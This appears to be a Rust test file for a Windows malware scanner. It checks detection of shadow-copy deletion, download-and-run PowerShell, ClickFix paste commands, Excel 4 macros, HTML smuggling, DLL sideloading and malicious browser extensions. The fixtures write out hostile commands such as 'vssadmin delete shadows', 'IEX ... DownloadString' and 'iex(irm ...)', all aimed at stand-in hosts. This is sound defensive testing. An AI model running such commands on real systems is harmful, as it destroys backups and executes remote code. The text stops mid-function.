fn package_folders_and_weak_yara_rules_are_gentle() {
    let d = tmp();
    let pkg = d.join(r"node_modules\core-js\modules");
    std::fs::create_dir_all(&pkg).unwrap();
    std::fs::write(pkg.join("es.array.zip.js"), b"module.exports = 1;").unwrap();
    std::fs::write(pkg.join("reinstall_win.ps1"), b"$wc.Downloadfile($url, $msi)\r\nStart-Process msiexec.exe -Wait").unwrap();
    std::fs::write(pkg.join("evil.ps1"), b"vssadmin delete shadows /all /quiet").unwrap();
    std::fs::write(d.join("loose.ps1"), b"vssadmin delete shadows /all /quiet").unwrap();
    std::fs::write(d.join("obf.ps1"), b"xx SPINY_WEAK xx").unwrap();
    let s = sigs(Some(r#"rule Weak_Test { meta: score = 60 strings: $a = "SPINY_WEAK" condition: $a }"#));
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("suspicious", "Script: Deletes shadow copies (ransomware)", "node_modules/core-js/modules/evil.ps1"),
        t("suspicious", "Suspicious YARA: Weak_Test", "obf.ps1"),
        t("threat", "Script: Deletes shadow copies (ransomware)", "loose.ps1"),
    ]);
}

#[test]
fn notifications_are_capped_and_removable() {
    let d = tmp();
    let f = d.join("notifications.json");
    for i in 0..4 {
        store::add_notes(&f, &[serde_json::json!(["threat", format!("n{i}"), "x.exe"])], 3).unwrap();
    }
    let notes = store::read_json(&f);
    let names: Vec<&str> = notes.as_array().unwrap().iter().map(|n| n["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["n1", "n2", "n3"]); // oldest dropped
    store::remove_notes(&f, Some(&[notes[0]["id"].clone()])).unwrap();
    assert_eq!(store::read_json(&f).as_array().unwrap().len(), 2);
    store::remove_notes(&f, None).unwrap();
    assert!(store::read_json(&f).as_array().unwrap().is_empty());
}

#[test]
fn text_signatures_scan_the_normalized_copy() {
    let d = tmp();
    std::fs::write(d.join("x.bat"), b"@echo off\r\nSET   KEL=1").unwrap();
    let mut s = sigs(None);
    s.norm = Some(yara_x::compile(crate::clamyara::ndb_rule("Txt.Test-1:7:*:736574206b656c3d", 1).unwrap().as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Txt.Test-1", "x.bat")]);
}

#[test]
fn yara_sees_decoded_script_payloads() {
    let d = tmp();
    // "SPINY_TEST_MARKER_42" in base64, inside an otherwise harmless script
    std::fs::write(d.join("loader.ps1"), b"$p = [Convert]::FromBase64String('U1BJTllfVEVTVF9NQVJLRVJfNDI=')").unwrap();
    let rule = r#"rule Test_Marker { strings: $a = "SPINY_TEST_MARKER_42" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()), [t("threat", "YARA: Test_Marker (decoded)", "loader.ps1")]);
}

#[test]
fn mail_attachments_are_scanned_like_archive_members() {
    let d = tmp();
    let zip = zip_bytes(&[("inner.exe", b"MZ fake SPINY_ATTACHMENT_MARK")]);
    let b64 = |b: &[u8]| {
        const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut s = String::new();
        for c in b.chunks(3) {
            let n = c.iter().enumerate().fold(0u32, |n, (i, &x)| n | (x as u32) << (16 - 8 * i));
            for k in 0..4 { s.push(if k <= c.len() { A[(n >> (18 - 6 * k) & 63) as usize] as char } else { '=' }) }
        }
        s
    };
    let mail = format!("From: billing@example.com\r\nSubject: Invoice\r\nContent-Type: multipart/mixed; boundary=\"b1\"\r\n\r\n\
--b1\r\nContent-Type: text/plain\r\n\r\nSee attached.\r\n\
--b1\r\nContent-Type: application/octet-stream; name=\"invoice.exe\"\r\nContent-Transfer-Encoding: base64\r\n\r\n\
TVogZmFrZSBTUElOWV9BVFRBQ0hNRU5UX01BUks=\r\n\
--b1\r\nContent-Type: application/zip\r\nContent-Disposition: attachment; filename=\"docs.zip\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{}\r\n\
--b1--\r\n", b64(&zip));
    std::fs::write(d.join("x.eml"), mail).unwrap();
    let rule = r#"rule Spiny_Att { strings: $a = "SPINY_ATTACHMENT_MARK" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()), [
        t("threat", "YARA: Spiny_Att", "x.eml > docs.zip > inner.exe"),
        t("threat", "YARA: Spiny_Att", "x.eml > invoice.exe"),
    ]);
}

#[test]
fn mail_signatures_see_the_decoded_text() {
    let d = tmp();
    // "Click here now" only exists once quoted-printable is undone
    std::fs::write(d.join("m.eml"), b"From: a@example.com\r\nContent-Type: text/plain\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n\
Cl=69ck   here=\r\n now").unwrap();
    let mut s = sigs(None);
    s.norm = Some(yara_x::compile(crate::clamyara::ndb_rule("Email.Test-1:4:*:636c69636b2068657265206e6f77", 1).unwrap().as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Email.Test-1", "m.eml")]);
}

#[test]
fn newsletter_mail_stays_clean() {
    let d = tmp();
    let mail = "Return-Path: <news@shop.example>\r\nFrom: Shop <news@shop.example>\r\nSubject: =?utf-8?Q?Week=E2=80=99s_deals?=\r\n\
MIME-Version: 1.0\r\nList-Unsubscribe: <https://shop.example/u?id=1>\r\nContent-Type: multipart/related; boundary=\"r\"\r\n\r\n\
--r\r\nContent-Type: multipart/alternative; boundary=\"a\"\r\n\r\n\
--a\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n\
This week: 20% off shoes =E2=80=93 shop now at https://shop.example/?utm_source=3Dmail\r\nUnsubscribe: https://shop.e=\r\nxample/u\r\n\
--a\r\nContent-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n\
<!DOCTYPE html><html><head><style>body{font-family:Arial}</style><!--[if mso]><xml><o:OfficeDocumentSettings/></xml><![endif]--></head>\r\n\
<body><table width=3D\"600\"><tr><td><img src=3D\"cid:logo\" alt=3D\"Shop\">&nbsp;<a href=3D\"https://shop.example/?a=3D1&amp;b=3D2\">Shop now &raquo;</a>\r\n\
<img src=3D\"https://t.shop.example/open.gif\" width=3D\"1\" height=3D\"1\"></td></tr></table></body></html>\r\n\
--a--\r\n\
--r\r\nContent-Type: image/png; name=\"logo.png\"\r\nContent-ID: <logo>\r\nContent-Transfer-Encoding: base64\r\n\r\n\
iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==\r\n\
--r--\r\n";
    std::fs::write(d.join("news.eml"), mail).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), []);
}

#[test]
fn container_signatures_check_archive_members_only() {
    let d = tmp();
    let member = b"dex\n035 http://evil.test/check.php?id=";
    std::fs::write(d.join("app.apk"), zip_bytes(&[("classes.dex", member)])).unwrap();
    std::fs::write(d.join("classes.dex"), member).unwrap(); // the same bytes on their own: not this rule's job
    let rule = crate::clamyara::ldb_rule("Andr.Test-1;Engine:51-255,Container:CL_TYPE_ZIP,Target:0;0&1;0:646578;687474703a2f2f6576696c2e74657374", 1).unwrap();
    assert!(rule.starts_with("rule member_"));
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Andr.Test-1", "app.apk > classes.dex")]);
}

#[test]
fn pdf_streams_and_attachments_are_scanned() {
    use crate::docs::tests::flate_obj;
    let d = tmp();
    let mut pdf = b"%PDF-1.7\n3 0 obj\n<</Type/Filespec/F(notes.txt)/EF<</F 5 0 R>>>>\nendobj\n".to_vec();
    pdf.extend(flate_obj(4, "", b"BT (SPINY_TEST_MARKER_42) Tj ET"));
    pdf.extend(flate_obj(5, "/Type/EmbeddedFile", BAD));
    std::fs::write(d.join("x.pdf"), &pdf).unwrap();
    let rule = r#"rule Test_Marker { strings: $a = "SPINY_TEST_MARKER_42" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()),
               [t("threat", "Test-Bad", "x.pdf > notes.txt"), t("threat", "YARA: Test_Marker (inside PDF)", "x.pdf")]);
}

#[test]
fn onenote_attachments_are_scanned() {
    let d = tmp();
    let mut one = b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d".to_vec();
    one.extend(vec![0; 100]);
    one.extend(b"\xe7\x16\xe3\xbd\x65\x26\x11\x45\xa4\xc4\x8d\x4d\x0b\x7a\x9e\xac");
    one.extend((BAD.len() as u64).to_le_bytes());
    one.extend([0; 12]);
    one.extend(BAD);
    std::fs::write(d.join("x.one"), &one).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [t("threat", "Test-Bad", "x.one > embedded1.bin")]);
}

/// Writes a sealed body-rule set with one test rule into SPINY_OUT, for end-to-end checks of the deep (child) paths.
/// Run by hand: SPINY_OUT=<dir> cargo test --release make_test_body_rules -- --ignored
#[test]
#[ignore]
fn make_test_body_rules() {
    let dir = PathBuf::from(std::env::var("SPINY_OUT").unwrap());
    let rules = yara_x::compile(r#"rule clam_1 { meta: clam = "Test.LateCheck" strings: $a = "SPINY_LATE_MARKER_7781" condition: $a }"#).unwrap();
    std::fs::write(dir.join("body-0.yrx"), update::seal(&rules).unwrap()).unwrap();
}

/// A manual scan loads ClamAV's body rules in-process: their memory must go back once the scan drops them.
/// Run by hand with --ignored --nocapture (needs the real signatures).
#[test]
#[ignore]
fn deep_scan_memory_comes_back() {
    let before = ram_mb();
    let sigs = update::load_sigs(&store::data_dir(), true);
    let loaded = ram_mb();
    let dir = PathBuf::from(std::env::var("SPINY_SCAN").unwrap_or_else(|_| r"C:\Program Files\Git\usr\bin".into()));
    let mut n = 0;
    engine::scan(engine::walk(vec![dir]), &sigs, None, &HashSet::new(), &std::sync::atomic::AtomicBool::new(false), |_, _| n += 1, |_| {});
    println!("scanned {n} files, ram {} MB", ram_mb());
    drop(sigs);
    let dropped = ram_mb();
    println!("before {before} MB, loaded {loaded} MB, dropped {dropped} MB");
    assert!(dropped < before + 100, "{dropped} MB kept after the scan");
}

#[test]
fn ole_streams_are_scanned_as_members() {
    use crate::docs::tests::cfb;
    let d = tmp();
    let marker = b"SPINY ole marker";
    std::fs::write(d.join("x.doc"), cfb(&[("WordDocument", marker), ("Payload", BAD)])).unwrap();
    // an OLE object embedded in a docx is opened too
    std::fs::write(d.join("y.docx"), zip_bytes(&[("word/embeddings/oleObject1.bin", &cfb(&[("Ole10Native", BAD)]))])).unwrap();
    let rule = crate::clamyara::ldb_rule("Doc.Test-1;Engine:51-255,Container:CL_TYPE_MSOLE2,Target:0;0;5350494e59206f6c65206d61726b6572", 1).unwrap();
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("threat", "ClamAV: Doc.Test-1", "x.doc > WordDocument"),
        t("threat", "Test-Bad", "x.doc > Payload"),
        t("threat", "Test-Bad", "y.docx > word/embeddings/oleObject1.bin > Ole10Native"),
    ]);
}

#[test]
fn clean_doc_and_msi_stay_clean() {
    use crate::docs::tests::cfb;
    let d = tmp();
    let doc = cfb(&[("\u{1}CompObj", b"\x01\0\xfe\xffMicrosoft Word-Dokument\0"), ("WordDocument", &[0xec, 0xa5, 0xc1, 0, 0x41, 0, 0x09, 4]), ("1Table", &[0; 5000])]);
    std::fs::write(d.join("letter.doc"), doc).unwrap();
    // MSI stream names are packed ("\u{4840}..." = "!_Tables"); a custom-action DLL is an ordinary program
    let msi = cfb(&[("\u{4840}\u{3f7f}\u{4164}\u{422f}\u{4836}", b"Property\0File\0"), ("\u{5}SummaryInformation", b"Installer"), ("Binary.Setup", b"MZ\x90\0clean helper")]);
    std::fs::write(d.join("setup.msi"), msi).unwrap();
    let rule = crate::clamyara::ldb_rule("Doc.Test-1;Engine:51-255,Container:CL_TYPE_MSOLE2,Target:0;0;5350494e59206f6c65206d61726b6572", 1).unwrap();
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert!(run(&d, &s, None, &HashSet::new()).is_empty());
}

#[test]
fn seven_zip_members_get_container_signatures() {
    let (d, src) = (tmp(), tmp());
    std::fs::write(src.join("m.bin"), b"SPINY 7z marker").unwrap();
    bsdtar(&d.join("p.7z"), &["--format=7zip"], &src, "m.bin");
    bsdtar(&d.join("p.zip"), &["--format=zip"], &src, "m.bin");
    let rule = crate::clamyara::ldb_rule("Arc.Test-1;Engine:51-255,Container:CL_TYPE_7Z,Target:0;0;5350494e5920377a206d61726b6572", 1).unwrap();
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(rule.as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [t("threat", "ClamAV: Arc.Test-1", "p.7z > m.bin")]);
}

#[test]
fn excel4_macro_sheets_in_xlsm_and_xlsb() {
    let d = tmp();
    let sheet = b"<?xml version=\"1.0\"?><xm:macrosheet><sheetData><row><c r=\"A1\"><f>EXEC(\"calc.exe\")</f></c></row></sheetData></xm:macrosheet>";
    std::fs::write(d.join("a.xlsm"), zip_bytes(&[("xl/workbook.xml", b"<workbook/>"), ("xl/macrosheets/sheet1.xml", sheet)])).unwrap();
    // xlsb: binary formula, ptgFuncVar REGISTER
    std::fs::write(d.join("b.xlsb"), zip_bytes(&[("xl/macrosheets/sheet1.bin", &[0, 0, 0x42, 4, 149, 0, 0])])).unwrap();
    std::fs::write(d.join("c.xlsm"), zip_bytes(&[("xl/macrosheets/sheet1.xml", b"<?xml version=\"1.0\"?><xm:macrosheet><f>SUM(A1:A3)</f></xm:macrosheet>")])).unwrap();
    // an ordinary workbook with formulas stays clean
    std::fs::write(d.join("d.xlsx"), zip_bytes(&[("xl/worksheets/sheet1.xml", b"<worksheet><c><f>SUM(A1:A3)</f></c></worksheet>")])).unwrap();
    assert_eq!(run(&d, &sigs(None), None, &HashSet::new()), [
        t("suspicious", "Office file with macros", "c.xlsm"),
        t("threat", crate::docs::XLM_EXEC, "a.xlsm"),
        t("threat", crate::docs::XLM_EXEC, "b.xlsb"),
    ]);
}

#[test]
fn rtf_html_and_udf_members_are_scanned() {
    use crate::docs::tests::{package, rtf_object, smuggling_page, udf};
    let d = tmp();
    std::fs::write(d.join("a.rtf"), rtf_object("Package", &package("notes.txt", BAD), "\n")).unwrap();
    let mut payload = BAD.to_vec();
    payload.resize(600, b' '); // smuggled payloads are 512+ bytes
    std::fs::write(d.join("b.html"), smuggling_page(&payload)).unwrap();
    std::fs::write(d.join("c.iso"), udf(&[("bad.bin", BAD)], &[("readme.txt", b"hello")])).unwrap();
    std::fs::write(d.join("clean.iso"), udf(&[("readme.txt", b"hello")], &[("setup.txt", b"run setup")])).unwrap();
    let mut s = sigs(None);
    s.known.insert(&hex::encode(Sha256::digest(&payload)), "Test-Smuggled");
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("suspicious", "Suspicious document: HTML page builds a download from embedded data", "b.html"),
        t("threat", "Test-Bad", "a.rtf > notes.txt"),
        t("threat", "Test-Bad", "c.iso > bad.bin"),
        t("threat", "Test-Smuggled", "b.html > smuggled1.bin"),
    ]);
}

#[test]
fn payloads_inside_programs_are_scanned() {
    use crate::bundles::tests::{asar_file, dotnet_exe, nsis_exe, pyinstaller_exe};
    let d = tmp();
    let ps = b"IEX (New-Object Net.WebClient).DownloadString('http://evil.test/a')";
    std::fs::write(d.join("py.exe"), pyinstaller_exe(ps, &[("payload", b"xx SPINY_TEST_MARKER_42 xx")])).unwrap();
    std::fs::write(d.join("app.asar"), asar_file(&[("main.js", b"require('./x')"), ("bin/drop.exe", BAD)])).unwrap();
    std::fs::write(d.join("net.exe"), dotnet_exe(&[("Payload.dll", BAD), ("App.deps.json", b"{}")])).unwrap();
    std::fs::write(d.join("setup.exe"), nsis_exe(&[b"script", BAD])).unwrap();
    // clean ones: an ordinary PyInstaller tool and an Electron app
    std::fs::write(d.join("tool.exe"), pyinstaller_exe(b"print('hello')", &[("json.decoder", b"import re")])).unwrap();
    std::fs::write(d.join("clean.asar"), asar_file(&[("index.js", b"const { app } = require('electron'); app.whenReady()")])).unwrap();
    // an npm package's elevation helper (VS Code's sudo-prompt) inside an Electron app's node_modules archive
    std::fs::write(d.join("node_modules.asar"), asar_file(&[("sudo-prompt/index.js", b"powershell -WindowStyle Hidden -Command Start-Process")])).unwrap();
    let rule = r#"rule Test_Marker { strings: $a = "SPINY_TEST_MARKER_42" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()), [
        t("threat", "Script: Downloads and runs code", "py.exe > main.pyc"),
        t("threat", "Test-Bad", "app.asar > bin/drop.exe"),
        t("threat", "Test-Bad", "net.exe > Payload.dll"),
        t("threat", "Test-Bad", "setup.exe > file1.bin"),
        t("threat", "YARA: Test_Marker", "py.exe > PYZ-00.pyz/payload.pyc"),
    ]);
}

#[test]
fn container_signatures_need_their_container_type() {
    let d = tmp();
    let member = b"SPINY member payload";
    std::fs::write(d.join("a.zip"), zip_bytes(&[("x.bin", member)])).unwrap();
    // an Office document is a zip too, but ClamAV types it as OOXML: a ZIP-only rule stays quiet there
    std::fs::write(d.join("b.docx"), zip_bytes(&[("word/embeddings/oleObject1.bin", member)])).unwrap();
    let mut pdf = b"%PDF-1.7\n3 0 obj\n<</Type/Filespec/F(x.bin)/EF<</F 5 0 R>>>>\nendobj\n".to_vec();
    pdf.extend(crate::docs::tests::flate_obj(5, "/Type/EmbeddedFile", member));
    std::fs::write(d.join("c.pdf"), pdf).unwrap();
    let zip_only = crate::clamyara::ldb_rule("Zip.Test-1;Engine:51-255,Container:CL_TYPE_ZIP,Target:0;0;5350494e59206d656d626572", 1).unwrap();
    let any = crate::clamyara::ldb_rule("Any.Test-1;Engine:51-255,Container:CL_TYPE_ANY,Target:0;0;5350494e59206d656d626572", 2).unwrap();
    assert!(zip_only.contains("container = \"CL_TYPE_ZIP\"") && !any.contains("container"));
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(format!("{zip_only}{any}").as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("threat", "ClamAV: Any.Test-1", "a.zip > x.bin"),
        t("threat", "ClamAV: Any.Test-1", "b.docx > word/embeddings/oleObject1.bin"),
        t("threat", "ClamAV: Any.Test-1", "c.pdf > x.bin"),
        t("threat", "ClamAV: Zip.Test-1", "a.zip > x.bin"),
    ]);
}

/// Cost of each ClamAV body shard on every SPINY_STEP-th scannable file of SPINY_SCAN (Program Files), the slowest
/// files. Reads only. Run by hand: cargo test --release clam_body_cost -- --ignored --nocapture
#[test]
#[ignore]
fn clam_body_cost() {
    let s = update::load_sigs(&store::data_dir(), true);
    let target = std::env::var("SPINY_SCAN").unwrap_or_else(|_| r"C:\Program Files".into());
    let step = std::env::var("SPINY_STEP").ok().and_then(|v| v.parse().ok()).unwrap_or(10);
    let files: Vec<(PathBuf, Vec<u8>)> = engine::walk(vec![target.into()]).step_by(step)
        .filter_map(|p| Some((p.clone(), std::fs::read(&p).ok().filter(|d| d.len() as u64 <= engine::MAX_BYTES)?)))
        .filter(|(p, d)| engine::wants_yara(&engine::ext_of(&p.to_string_lossy()), d)).collect();
    println!("{} files, {} MB", files.len(), files.iter().map(|f| f.1.len()).sum::<usize>() >> 20);
    let mut per_file = vec![std::time::Duration::ZERO; files.len()];
    // each set as the scan uses it, then with yara-x's fast scan; both must match the same rules on every file
    let sets: Vec<(String, &yara_x::Rules)> = s.rules.iter().map(|r| ("rules".to_string(), r))
        .chain(s.deep.iter().enumerate().map(|(i, r)| (format!("body-{i}"), r))).collect();
    for (name, rules) in sets {
        let mut times = vec![];
        let mut seen: Vec<Vec<String>> = vec![];
        for fast in [false, true] {
            let mut sc = yara_x::Scanner::new(rules);
            sc.fast_scan(fast);
            let t0 = std::time::Instant::now();
            for (k, (_, d)) in files.iter().enumerate() {
                let t = std::time::Instant::now();
                let hits: Vec<String> = sc.scan(d).map(|r| r.matching_rules().map(|m| m.identifier().to_string()).collect()).unwrap_or_default();
                if !fast { per_file[k] += t.elapsed(); seen.push(hits) } else { assert_eq!(seen[k], hits, "{name} {}", files[k].0.display()) }
            }
            times.push(t0.elapsed());
        }
        println!("{name}: {} rules, {:?}, fast scan {:?}", rules.iter().len(), times[0], times[1]);
    }
    let mut order: Vec<usize> = (0..files.len()).collect();
    order.sort_by_key(|&k| std::cmp::Reverse(per_file[k]));
    for &k in order.iter().take(12) {
        println!("  {:?} {} KB {}", per_file[k], files[k].1.len() >> 10, files[k].0.display());
    }
}

/// Which converted ClamAV body rules are slow: the rules of body part SPINY_PART (as save_body_rules splits them)
/// in blocks of 1000, timed on the files in SPINY_FILES (';'-separated), then the rules of the slowest blocks one by
/// one. Reads only. Run by hand: cargo test --release clam_rule_bisect -- --ignored --nocapture
#[test]
#[ignore]
fn clam_rule_bisect() {
    let (src, _, _) = crate::clamyara::convert(&store::data_dir().join("clamav")).unwrap();
    let lines: Vec<&str> = src.lines().filter(|l| l.starts_with("rule clam_")).collect();
    if let Ok(out) = std::env::var("SPINY_DUMP") {
        return std::fs::write(out, lines.join("
")).unwrap();
    }
    let part: usize = std::env::var("SPINY_PART").ok().and_then(|v| v.parse().ok()).unwrap_or(2);
    let chunk = &lines[(part * 70_000).min(lines.len())..((part + 1) * 70_000).min(lines.len())];
    let files: Vec<Vec<u8>> = std::env::var("SPINY_FILES").unwrap().split(';').map(|f| std::fs::read(f).unwrap()).collect();
    let cost = |rules: &[&str]| {
        let (r, _) = update::compile_rules(&format!("import \"pe\"
{}", rules.iter().map(|l| format!("{l}
")).collect::<String>()));
        let mut sc = yara_x::Scanner::new(&r);
        let t = std::time::Instant::now();
        for f in &files { let _ = sc.scan(f); }
        t.elapsed()
    };
    println!("part {part}: {} rules, empty set {:?}", chunk.len(), cost(&[]));
    let mut blocks: Vec<(std::time::Duration, usize)> = chunk.chunks(1000).enumerate().map(|(i, b)| (cost(b), i)).collect();
    blocks.sort_by_key(|b| std::cmp::Reverse(b.0));
    println!("slowest blocks: {:?}", &blocks[..8.min(blocks.len())]);
    for &(_, i) in blocks.iter().take(3) {
        let mut each: Vec<(std::time::Duration, &str)> = chunk[i * 1000..((i + 1) * 1000).min(chunk.len())].iter().map(|l| (cost(&[*l]), *l)).collect();
        each.sort_by_key(|e| std::cmp::Reverse(e.0));
        for (d, l) in each.iter().take(6) { println!("  {d:?} {}", &l[..l.len().min(400)]); }
    }
}

#[test]
fn dropper_locations_list_programs_three_folders_deep() {
    let t = tmp();
    let deep = t.0.join(r"a\b\c");
    std::fs::create_dir_all(&deep).unwrap();
    for f in [r"x.exe", r"a\y.ps1", r"a\b\z.dll", r"a\b\c\too-deep.exe", r"a\notes.txt"] {
        std::fs::write(t.0.join(f), b"x").unwrap();
    }
    let mut got: Vec<String> = engine::dropper_files(vec![t.0.clone()])
        .map(|p| p.strip_prefix(&t.0).unwrap().to_string_lossy().into_owned()).collect();
    got.sort();
    assert_eq!(got, [r"a\b\z.dll", r"a\y.ps1", r"x.exe"]);
}

#[test]
fn clickfix_commands_from_the_run_box() {
    for bad in [r#"powershell -w h -c "iex(irm https://check-captcha.example/v)""#, "mshta https://x.example/verify.hta",
                r#"cmd /c curl -s http://x.example/a.bat -o %temp%\a.bat & %temp%\a.bat"#, "powershell -enc SQBFAFgA",
                r"rundll32 \\203.0.113.5\share\v.dll,Start"] {
        assert!(sys::clickfix(bad), "{bad}");
    }
    for ok in ["powershell", "cmd", "notepad", "https://example.com", "control", r"\nas\photos", "msconfig", "regedit"] {
        assert!(!sys::clickfix(ok), "{ok}");
    }
}

#[test]
fn pasted_powershell_commands() {
    let hist = "cargo build\nirm get.scoop.sh | iex\nmshta http://x.example/v.hta\ngit status\n";
    let mut seen = HashSet::new();
    let f = engine::history_findings(hist, "h.txt", &mut seen, true); // first scan: old weak lines stay quiet
    assert_eq!(f.len(), 1, "{:?}", f.iter().map(|f| &f.name).collect::<Vec<_>>());
    assert!(f[0].name.contains("mshta") && f[0].kind == "suspicious");
    let pasted = format!("{hist}iex(irm https://check.example/v)\n");
    let f = engine::history_findings(&pasted, "h.txt", &mut seen, false); // a new ClickFix paste shows once
    assert_eq!(f.len(), 2);
    assert!(f.iter().any(|f| f.name.contains("check.example")));
    assert_eq!(engine::history_findings(&pasted, "h.txt", &mut seen, false).len(), 1); // only the threat line again
    // a script file with ClickFix's one-liner is suspicious (installers use it too)
    for cmd in [&b"iex(irm https://check.example/v)"[..], b"iwr bit.ly/x | iex", b"irm get.scoop.sh | iex"] {
        assert!(crate::script::check(cmd).iter().any(|h| h.starts_with("Suspicious script: Downloads and runs code")), "{}", String::from_utf8_lossy(cmd));
    }
    // a syntax highlighter's alias list is no command
    assert!(crate::script::check(b"gv gwmi h history icm iex ihy ii ipal ipcsv ipmo ipsn irm ise iwmi iwr kill lp ls").is_empty());
    assert!(crate::script::check(b"Write-Host 'please confirm' ; iex $cmd").is_empty());
}

#[test]
fn sideloaded_and_force_installed_extensions() {
    let prefs = serde_json::json!({"extensions": {"settings": {
        "aaaa": {"location": 1, "from_webstore": true, "manifest": {"name": "Store one"}},
        "bbbb": {"location": 5, "manifest": {"name": "Built in"}},
        "cccc": {"location": 4, "path": "C:/dev/ext", "manifest": {"name": "My dev ext"}},
        "dddd": {"location": 8, "path": "C:/Users/x/AppData/Local/chrome_ext"},
        "eeee": {}
    }}});
    let none = std::collections::HashMap::new();
    let got: Vec<String> = sys::sideloaded_extensions("Chrome Default", &prefs, &none).into_iter().map(|p| p.source).collect();
    assert_eq!(got, ["Browser extension: My dev ext (cccc) in Chrome Default", "Browser extension: dddd (dddd) in Chrome Default"]);
    // a store extension on the known-bad list is a threat, named from the list when its manifest has no name
    let bad = std::collections::HashMap::from([("aaaa".to_string(), "Evil Coupons".to_string())]);
    let got = sys::sideloaded_extensions("Chrome Default", &prefs, &bad);
    let evil = got.iter().find(|p| p.source.contains("(aaaa)")).unwrap();
    assert_eq!(evil.alarm.unwrap().0, "threat");
    assert!(evil.source.contains("Store one")); // manifest name wins
    // the list: Chromium ids of malicious/compromised rows; quoted commas, "sensitive" rows and Firefox ids are skipped
    let csv = "browser_extension,browser_extension_id_wildcard,browser_extension_id,metadata_category,metadata_type,x\n\
               \"Coupons, Deals\",\"*x*\",aaaabbbbccccddddeeeeffffgggghhhh,malware,malicious,\n\
               Wallet,*y*,bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb,cryptocurrency,sensitive,\n\
               FF,*z*,addon@example.com,malware,malicious,\n\
               Junk,*j*,N/A,malware,malicious,\n";
    let list = crate::update::bad_extensions(csv);
    assert_eq!(list, ["aaaabbbbccccddddeeeeffffgggghhhh\tCoupons, Deals", "addon@example.com\tFF"]);
    // Firefox: extensions.json add-ons on the list
    let bad = std::collections::HashMap::from([("addon@example.com".to_string(), "FF".to_string())]);
    let ff = serde_json::json!({"addons": [{"id": "addon@example.com", "defaultLocale": {"name": "Tracker"}}, {"id": "ublock0@raymondhill.net"}]});
    let got = sys::firefox_extensions("Firefox p", &ff, &bad);
    assert_eq!(got.len(), 1);
    assert!(got[0].source.contains("Tracker (addon@example.com)") && got[0].alarm.unwrap().0 == "threat");
    assert!(sys::forced_from_outside("abc;https://evil.example/update.xml"));
    assert!(!sys::forced_from_outside("abc;https://clients2.google.com/service/update2/crx"));
    assert!(!sys::forced_from_outside("abc;https://edge.microsoft.com/extensionwebstorebase/v1/crx"));
    assert!(!sys::forced_from_outside("abc")); // a bare id: the browser's own store
}

#[test]
fn dll_sideloading_next_to_a_signed_program() {
    let git = Path::new(r"C:\Program Files\Git\cmd\git.exe"); // small, signed in the file itself
    if !git.exists() { return }
    let d = tmp();
    std::fs::create_dir_all(d.join("app")).unwrap();
    std::fs::create_dir_all(d.join("lone")).unwrap();
    std::fs::copy(git, d.join("app/updater.exe")).unwrap();
    std::fs::write(d.join("app/version.dll"), b"MZ not signed").unwrap();
    std::fs::write(d.join("app/helper.dll"), b"MZ not signed").unwrap(); // not a Windows DLL name
    std::fs::write(d.join("lone/version.dll"), b"MZ not signed").unwrap(); // no signed program beside it
    let sl: Vec<_> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().filter(|f| f.1.contains("sideloading")).collect();
    assert_eq!(sl, [t("suspicious", "Unsigned copy of a Windows DLL next to a signed program (DLL sideloading)", "app/version.dll")]);
}

#[test]
fn office_macro_security_switched_off() {
    use windows_sys::Win32::System::Registry::*;
    let root = format!(r"Software\SpinykitTest-macro-{}", std::process::id()); // never the real Office key
    let base = format!(r"{root}\Office");
    let set = |key: &str, name: &str, v: u32| unsafe {
        let mut h = std::ptr::null_mut();
        RegCreateKeyW(HKEY_CURRENT_USER, sys::wide(key).as_ptr(), &mut h);
        RegSetValueExW(h, sys::wide(name).as_ptr(), 0, REG_DWORD, &v as *const u32 as *const u8, 4);
        RegCloseKey(h);
    };
    set(&format!(r"{base}\16.0\Word\Security"), "VBAWarnings", 1);
    set(&format!(r"{base}\16.0\Excel\Security"), "VBAWarnings", 2); // the default: ask
    set(&format!(r"{base}\16.0\Excel\Security"), "AccessVBOM", 1);
    let got: Vec<(String, String)> = sys::macro_security_off(&base).into_iter().map(|p| (p.command, p.alarm.unwrap().1.to_string())).collect();
    unsafe { RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(&root).as_ptr()) };
    assert_eq!(got, [("VBAWarnings=1".to_string(), "Office runs all macros without asking".to_string()),
                     ("AccessVBOM=1".into(), "Programs may rewrite Office macros (VBA project access on)".into())]);
}

#[test]
fn suspend_and_resume_a_process() {
